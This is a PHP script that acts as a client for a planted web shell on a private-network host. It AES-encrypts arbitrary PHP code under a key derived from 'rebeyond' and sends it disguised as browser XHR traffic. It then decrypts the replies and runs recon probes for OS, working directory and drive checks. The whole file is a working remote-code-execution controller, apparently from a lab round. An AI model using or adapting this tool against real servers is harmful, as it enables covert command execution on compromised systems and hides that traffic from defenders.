<?php
require_once __DIR__ . '/../kaba-connect/../traffic/browser_headers.php';
$url = "http://192.168.142.137:8085/a_round2_form_encresp.php";
$key = substr(md5("rebeyond"), 0, 16);
$zeroIV = str_repeat(chr(0), 16);

function t($code) {
    global $url, $key, $zeroIV;
    $ctx = stream_context_create(array("http" => array(
        "method" => "POST",
        "header" => implode("\r\n", browser_headers("xhr", $url, "application/x-www-form-urlencoded; charset=UTF-8")) . "\r\n",
        "content" => "d=" . urlencode(base64_encode(openssl_encrypt("create_function|" . $code, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $zeroIV))),
        "timeout" => 15,
        "ignore_errors" => true,
    )));
    $resp = @file_get_contents($url, false, $ctx);
    if ($resp === false || $resp === null) { echo "ERR no resp\n"; return; }
    $X = pack("H*", preg_replace('/[^0-9a-fA-F].*$/', '', (string)$resp));
    $tp = openssl_encrypt($X, "AES-128-CBC", $key, OPENSSL_RAW_DATA | OPENSSL_ZERO_PADDING, $zeroIV);
    preg_match('/^[0-9a-fA-F]+/', (string)$tp, $m);
    echo "[" . substr($code, 0, 30) . "] => [" . pack("H*", $m[0]) . "]\n";
}

t("echo 'PONGKABA2OK';");
t("echo PHP_OS;");
t("echo getcwd();");
t("echo PHP_OS.'|'.getcwd();");
t("\$o=@is_dir('C:\\\\');var_dump(\$o);");
